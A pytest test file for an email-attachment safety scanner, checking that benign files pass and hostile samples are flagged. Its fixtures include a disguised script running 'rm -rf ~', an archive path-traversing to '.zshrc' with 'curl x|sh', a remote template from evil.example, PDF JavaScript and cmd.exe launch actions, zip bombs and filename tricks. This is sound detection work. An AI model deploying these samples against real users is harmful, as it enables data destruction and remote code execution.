"""The attachment safety scanner, against realistic good and bad files."""

import gzip
import io
import stat
import tarfile
import zipfile
import zlib

import pytest

from filekeeper.safety import DANGEROUS, SAFE, SUSPICIOUS, SafetySettings, Scanner, sender_findings, sniff
from conftest import unix_only

PDF = b"%PDF-1.4\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n" + b"0" * 2000 + b"\n%%EOF"
JPEG = b"\xff\xd8\xff\xe0" + b"1" * 3000


def pe_bytes() -> bytes:
    data = bytearray(512)
    data[0:2] = b"MZ"
    data[0x3C:0x40] = (0x80).to_bytes(4, "little")
    data[0x80:0x84] = b"PE\x00\x00"
    return bytes(data)


def make_zip(members: dict[str, bytes], *, compression=zipfile.ZIP_DEFLATED) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression) as zf:
        for name, data in members.items():
            zf.writestr(name, data)
    return buf.getvalue()


def make_docx(extra: dict[str, bytes] | None = None, document_rels: bytes | None = None) -> bytes:
    members = {
        "[Content_Types].xml": b'<?xml version="1.0"?><Types/>',
        "word/document.xml": b"<w:document/>",
        "word/_rels/document.xml.rels": document_rels or b'<Relationships><Relationship Id="rId1" '
        b'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" '
        b'Target="https://example.com" TargetMode="External"/></Relationships>',
    }
    members.update(extra or {})
    return make_zip(members)


def make_tar(members: dict[str, bytes], mode="w:gz") -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode=mode) as tf:
        for name, data in members.items():
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def encrypt_flag(zip_bytes: bytes) -> bytes:
    """Mark every entry as password-protected (general-purpose flag bit 0)."""
    data = bytearray(zip_bytes)
    for sig, pos in ((b"PK\x03\x04", 6), (b"PK\x01\x02", 8)):
        i = 0
        while (i := data.find(sig, i)) >= 0:
            data[i + pos] |= 1
            i += 4
    return bytes(data)


@pytest.fixture
def scanner():
    return Scanner(SafetySettings(clamav="off"))


def verdict(scanner, name, data, **kw):
    return scanner.scan(name, data, **kw)


# --------------------------------------------------------------------------- things that must stay safe


@pytest.mark.parametrize("name,data", [
    ("statement.pdf", PDF),
    ("photo.jpg", JPEG),
    ("notes.docx", make_docx()),                       # hyperlinks are fine
    ("data.csv", b"MZ-1042,Smith,12.50\nMZ-1043,Jones,8.00\n"),   # starts with "MZ" but is text
    ("script-notes.txt", b"#!/bin/bash\necho this is a text file about scripts\n"),
    ("photos.zip", make_zip({"a.jpg": JPEG, "b.jpg": JPEG + b"x", "docs/report.pdf": PDF})),
    ("mac.zip", make_zip({"report.pdf": PDF, "__MACOSX/._report.pdf": b"\x00\x05\x16\x07" + b"0" * 50})),
    ("backup.tar.gz", make_tar({"a.txt": b"hello", "b.pdf": PDF})),
    ("unnamed-text.txt", b"just words"),
    ("empty-ish.png", b"\x89PNG\r\n\x1a\n" + b"0" * 100),
    ("diagram.svg", b'<svg xmlns="http://www.w3.org/2000/svg"><rect width="10" height="10"/></svg>'),
    ("legacy.doc", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"0" * 2000),
    ("forwarded.eml", b"From: a@b.c\nSubject: hi\nContent-Type: text/plain\n\nhello\n"),
])
def test_ordinary_files_are_safe(scanner, name, data):
    v = verdict(scanner, name, data)
    assert v.status == SAFE, v.reasons


# --------------------------------------------------------------------------- dangerous


def test_program_disguised_as_a_document(scanner):
    v = verdict(scanner, "invoice.pdf", pe_bytes())
    assert v.status == DANGEROUS and "disguised-executable" in v.codes
    v = verdict(scanner, "picture.jpg", b"\x7fELF" + b"0" * 100)
    assert v.status == DANGEROUS
    v = verdict(scanner, "report.docx", b"#!/bin/sh\nrm -rf ~\n")
    assert v.status == DANGEROUS and "disguised-executable" in v.codes
    v = verdict(scanner, "notes", b"\xcf\xfa\xed\xfe" + b"0" * 100)  # Mach-O with no extension
    assert v.status == DANGEROUS


@pytest.mark.parametrize("name", [
    "setup.exe", "Invoice.SCR", "run.bat", "macro.vbs", "x.js", "Install.pkg", "disk.dmg", "tool.command",
    "readme.lnk", "a.iso", "evil.jar", "script.ps1", "app.msi", "help.hta", "Open Me.webloc", "a.scpt",
])
def test_dangerous_types_by_extension(scanner, name):
    assert verdict(scanner, name, b"anything").status == DANGEROUS


def test_double_extension_and_unicode_tricks(scanner):
    v = verdict(scanner, "invoice.pdf.exe", b"x")
    assert v.status == DANGEROUS and {"double-extension", "dangerous-type"} <= set(v.codes)
    v = verdict(scanner, "photo.jpg.html", b"<html></html>")
    assert v.status == DANGEROUS and "double-extension" in v.codes
    v = verdict(scanner, "report‮fdp.exe", b"x")  # right-to-left override makes it read "reportexe.pdf"
    assert v.status == DANGEROUS and "filename-trick" in v.codes
    v = verdict(scanner, "invoice.pdf" + " " * 30 + ".pdf", PDF)
    assert v.status == SUSPICIOUS and "filename-trick" in v.codes


def test_archives_with_programs_inside(scanner):
    assert verdict(scanner, "docs.zip", make_zip({"readme.txt": b"hi", "setup.exe": b"MZ"})).status == DANGEROUS
    assert verdict(scanner, "docs.zip", make_zip({"photo.jpg": pe_bytes()})).status == DANGEROUS  # disguised
    assert verdict(scanner, "tools.tar.gz", make_tar({"install.sh": b"echo"})).status == DANGEROUS
    assert verdict(scanner, "app.zip", make_zip({"Foo.app/Contents/Info.plist": b"x"})).status == DANGEROUS
    assert verdict(scanner, "evil.zip", make_zip({"../../.zshrc": b"curl x|sh"})).status == DANGEROUS
    deep = make_zip({"payload.exe": b"x"})
    for _ in range(2):
        deep = make_zip({"inner.zip": deep})
    v = verdict(scanner, "layers.zip", deep)
    assert v.status == DANGEROUS and "archive-executable" in v.codes
    assert verdict(scanner, "mail.zip", make_zip({"m.eml": b"Subject: x\n\n"})).status == SAFE
    inner = (b"From: a@b.c\nSubject: x\nMIME-Version: 1.0\nContent-Type: multipart/mixed; boundary=B\n\n--B\n"
             b"Content-Type: text/plain\n\nhi\n--B\nContent-Type: application/octet-stream\n"
             b'Content-Disposition: attachment; filename="update.exe"\nContent-Transfer-Encoding: base64\n\nTVo=\n--B--\n')
    assert verdict(scanner, "forwarded.eml", inner).status == DANGEROUS


def test_unreadable_members_collapse_into_one_finding(scanner):
    """Python refuses some oddly built archives (overlapping entries); that must read as one clear finding."""
    from filekeeper.safety import Finding, SUSPICIOUS, _collapse_unreadable

    many = [Finding("archive-uninspectable", SUSPICIOUS, f"a{i}.zip could not be read") for i in range(50)]
    merged = _collapse_unreadable(many)
    assert len(merged) == 1 and merged[0].detail.startswith("50 files inside could not be read")
    locked = verdict(scanner, "assets.zip", encrypt_flag(make_zip({f"img{i}.png": b"x" * 50 for i in range(40)})))
    assert locked.codes == ["archive-encrypted"] and locked.reasons.startswith("40 files inside are password-protected")


def test_gzip_of_a_program(scanner):
    v = verdict(scanner, "notes.gz", gzip.compress(pe_bytes()))
    assert v.status == DANGEROUS


def test_hostile_archives_are_refused_not_unpacked():
    scanner = Scanner(SafetySettings(clamav="off", max_unpacked_mb=50))
    bomb = make_zip({"zeros.bin.txt": b"\0" * (60 * 1024 * 1024)})
    assert len(bomb) < 200_000
    v = verdict(scanner, "big.zip", bomb)
    assert v.status == SUSPICIOUS and "archive-bomb" in v.codes
    tar_bomb = make_tar({"zeros.txt": b"\0" * (60 * 1024 * 1024)})
    assert "archive-bomb" in verdict(scanner, "big.tar.gz", tar_bomb).codes
    many = make_zip({f"f{i}.txt": b"x" for i in range(20_100)})
    assert "archive-large" in verdict(scanner, "many.zip", many).codes
    assert verdict(scanner, "big-but-fine.zip", make_zip({f"f{i}.txt": b"x" for i in range(6000)})).status == SAFE


# --------------------------------------------------------------------------- suspicious


def test_password_protected_and_opaque_archives_are_held(scanner):
    locked = encrypt_flag(make_zip({"statement.pdf": PDF}))
    v = verdict(scanner, "docs.zip", locked)
    assert v.status == SUSPICIOUS and "archive-encrypted" in v.codes
    for name, data in (("a.rar", b"Rar!\x1a\x07\x00" + b"0" * 50), ("a.7z", b"7z\xbc\xaf\x27\x1c" + b"0" * 50)):
        v = verdict(scanner, name, data)
        assert v.status == SUSPICIOUS and "archive-uninspectable" in v.codes


def test_office_macros_and_remote_templates(scanner):
    assert verdict(scanner, "budget.xlsm", make_docx()).status == SUSPICIOUS  # macro-enabled type
    v = verdict(scanner, "offer.docx", make_docx({"word/vbaProject.bin": b"\x00" * 100}))
    assert v.status == SUSPICIOUS and "macro" in v.codes   # macros hidden behind a plain .docx name
    rels = (b'<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/'
            b'relationships/attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>')
    v = verdict(scanner, "invoice.docx", make_docx(document_rels=rels))
    assert v.status == SUSPICIOUS and "remote-content" in v.codes
    ole = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"0" * 500 + "_VBA_PROJECT".encode("utf-16-le") + b"0" * 500
    v = verdict(scanner, "old.doc", ole)
    assert v.status == SUSPICIOUS and "macro" in v.codes
    v = verdict(scanner, "x.docx", make_docx({"word/embeddings/payload.exe": b"x"}))
    assert v.status == DANGEROUS
    v = verdict(scanner, "x.docx", make_docx({"word/embeddings/oleObject1.bin": b"\x00" * 50}))
    assert v.status == SAFE
    odf = make_zip({"mimetype": b"application/vnd.oasis.opendocument.text", "META-INF/manifest.xml": b"<m/>",
                    "Basic/Standard/Module1.xml": b"<script/>"})
    assert "macro" in verdict(scanner, "form.odt", odf).codes
    rtf = b"{\\rtf1 hello {\\object\\objemb{\\*\\objdata 0105000002}}}"
    assert "rtf-object" in verdict(scanner, "memo.rtf", rtf).codes


def test_pdf_features(scanner):
    js = PDF.replace(b"/Type /Catalog", b"/Type /Catalog /OpenAction << /S /JavaScript /JS (app.alert(1)) >>")
    v = verdict(scanner, "form.pdf", js)
    assert v.status == SUSPICIOUS and "pdf-javascript" in v.codes
    hidden = PDF.replace(b"/Type /Catalog", b"/Type /Catalog /AA << /O << /S /J#61vaScript /JS (x) >> >>")
    assert "pdf-javascript" in verdict(scanner, "form.pdf", hidden).codes
    launch = PDF.replace(b"/Type /Catalog", b"/Type /Catalog /OpenAction << /S /Launch /F (cmd.exe) >>")
    assert "pdf-launch" in verdict(scanner, "x.pdf", launch).codes
    embedded = PDF.replace(b"/Type /Catalog", b"/Type /Catalog /Names << /EmbeddedFiles 3 0 R >> /Type /EmbeddedFile")
    assert "pdf-embedded-file" in verdict(scanner, "x.pdf", embedded).codes
    # the same action inside a compressed object stream
    objstm = zlib.compress(b"<< /S /JavaScript /JS (app.alert(1)) >>")
    packed = (b"%PDF-1.5\n1 0 obj\n<< /Type /ObjStm /N 1 /First 5 /Filter /FlateDecode >>\nstream\n" + objstm
              + b"\nendstream\nendobj\n%%EOF")
    assert "pdf-javascript" in verdict(scanner, "packed.pdf", packed).codes
    # random bytes inside a stream that happen to spell /JS must not trigger anything
    benign = b"%PDF-1.4\n1 0 obj\n<< /Length 20 >>\nstream\n\x00/JS (\x01/JavaScript\nendstream\nendobj\n%%EOF"
    assert verdict(scanner, "image-heavy.pdf", benign).status == SAFE
    assert "type-mismatch" in verdict(scanner, "fake.pdf", b"<html><script>x</script></html>").codes


def test_html_and_svg(scanner):
    v = verdict(scanner, "login.html", b"<html><form action='http://evil'></form></html>")
    assert v.status == SUSPICIOUS and "html" in v.codes
    v = verdict(scanner, "logo.svg", b'<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>')
    assert v.status == SUSPICIOUS and "script-in-svg" in v.codes
    v = verdict(scanner, "photo.jpg", b"<html><body>hi</body></html>")
    assert v.status == SUSPICIOUS and "type-mismatch" in v.codes


def test_unrecognised_images_and_documents_are_not_over_flagged(scanner):
    assert verdict(scanner, "scan.jpg", b"\x00" * 100).status == SAFE         # unknown bytes, nothing wrong
    assert verdict(scanner, "photo.jpeg", b"\x89PNG\r\n\x1a\n" + b"0" * 50).status == SAFE  # wrong image type
    assert verdict(scanner, "x.heic", b"\x00\x00\x00\x18ftypheic" + b"0" * 50).status == SAFE
    assert verdict(scanner, "broken.docx", b"PK" + b"0" * 900).status == SAFE   # damaged: nothing can open it


# --------------------------------------------------------------------------- sender + policy


def test_sender_authentication():
    assert sender_findings([]) == []
    assert sender_findings(["mx.google.com; spf=pass; dkim=pass; dmarc=pass header.from=bank.com"]) == []
    assert sender_findings(["mx.google.com; dkim=pass; spf=softfail; dmarc=pass"]) == []
    assert sender_findings(["mx.example; spf=fail smtp.mailfrom=x; dkim=none; dmarc=pass"])[0].code == "sender-spoofed"
    assert sender_findings(["mx.example; spf=pass; dkim=pass; dmarc=fail (p=reject)"])[0].code == "sender-spoofed"
    assert sender_findings(["mx.example; spf=fail; dkim=pass"]) == []   # a valid signature outweighs SPF alone


def test_forged_sender_holds_even_clean_files(scanner):
    v = verdict(scanner, "statement.pdf", PDF, sender_email="billing@bank.com",
                auth_results=["mx.google.com; spf=fail; dkim=none; dmarc=fail"])
    assert v.status == SUSPICIOUS and v.codes == ["sender-spoofed"]
    off = Scanner(SafetySettings(clamav="off", check_sender_auth=False))
    assert verdict(off, "statement.pdf", PDF, auth_results=["dmarc=fail"]).status == SAFE


def test_trusted_senders_skip_suspicious_checks_but_never_dangerous_ones():
    s = Scanner(SafetySettings(clamav="off", trusted_senders=["irs.gov", "*@school.edu"]))
    form = PDF.replace(b"/Type /Catalog", b"/Type /Catalog /AA << /S /JavaScript /JS (x) >>")
    assert s.scan("f1040.pdf", form, sender_email="noreply@irs.gov").status == SAFE
    assert s.scan("f1040.pdf", form, sender_email="noreply@irs.gov.evil.example").status == SUSPICIOUS
    assert s.scan("setup.exe", b"x", sender_email="noreply@irs.gov").status == DANGEROUS
    assert s.scan("invoice.pdf", pe_bytes(), sender_email="t@school.edu").status == DANGEROUS
    # trust does not survive a failed authentication check
    v = s.scan("f1040.pdf", form, sender_email="noreply@irs.gov", auth_results=["dmarc=fail"])
    assert v.status == SUSPICIOUS and "sender-spoofed" in v.codes


def test_allow_lists():
    s = Scanner(SafetySettings(clamav="off", allow=["pdf-javascript", "macro-file"]))
    form = PDF.replace(b"/Type /Catalog", b"/Type /Catalog /AA << /S /JavaScript /JS (x) >>")
    assert s.scan("form.pdf", form).status == SAFE
    assert s.scan("budget.xlsm", make_docx()).status == SAFE
    assert s.scan("setup.exe", b"x").status == DANGEROUS           # `allow` never covers programs
    s = Scanner(SafetySettings(clamav="off", allow_extensions=[".command"], extra_dangerous_extensions=[".foo"]))
    assert s.scan("tool.command", b"x").status == SAFE
    assert s.scan("a.foo", b"x").status == DANGEROUS


def test_sniff_basics():
    assert sniff(pe_bytes()) == "pe"
    assert sniff(b"MZ-1042,Smith") is None
    assert sniff(PDF) == "pdf" and sniff(JPEG) == "jpeg" and sniff(b"") is None


# --------------------------------------------------------------------------- ClamAV (stand-in binary)

FAKE_CLAMDSCAN = """#!/bin/sh
rc=0
for f in "$@"; do
  case "$f" in --*) continue;; esac
  if grep -q EICAR "$f"; then echo "$f: Eicar-Test-Signature FOUND"; rc=1; else echo "$f: OK"; fi
done
exit $rc
"""


def install_fake(tmp_path, monkeypatch, body):
    bindir = tmp_path / "bin"
    bindir.mkdir()
    exe = bindir / "clamdscan"
    exe.write_text(body)
    exe.chmod(exe.stat().st_mode | stat.S_IEXEC)
    monkeypatch.setenv("PATH", f"{bindir}:/usr/bin:/bin")


@unix_only
def test_clamav_flags_known_malware(tmp_path, monkeypatch):
    install_fake(tmp_path, monkeypatch, FAKE_CLAMDSCAN)
    s = Scanner(SafetySettings(clamav="auto"))
    good, bad = ("a.pdf", PDF), ("b.pdf", PDF + b"X5O!P%@AP EICAR-STANDARD-ANTIVIRUS-TEST-FILE")
    v_good, v_bad = s.scan_many([good, bad])
    assert v_good.status == SAFE
    assert v_bad.status == DANGEROUS and "malware" in v_bad.codes and "Eicar" in v_bad.reasons
    # files already judged dangerous are not sent to ClamAV; clean mail costs one call
    assert s.scan("a.exe", b"EICAR").codes == ["dangerous-type"]


@unix_only
def test_clamav_failure_never_blocks_saving(tmp_path, monkeypatch):
    install_fake(tmp_path, monkeypatch, "#!/bin/sh\necho 'ERROR: Could not connect to clamd' >&2\nexit 2\n")
    s = Scanner(SafetySettings(clamav="auto"))
    assert s.scan("a.pdf", PDF).status == SAFE
    assert s.clam_broken  # reported once, then skipped for the rest of the run


def test_clamav_absent_is_fine(tmp_path, monkeypatch):
    monkeypatch.setenv("PATH", "/nonexistent")
    assert Scanner(SafetySettings(clamav="auto")).scan("a.pdf", PDF).status == SAFE
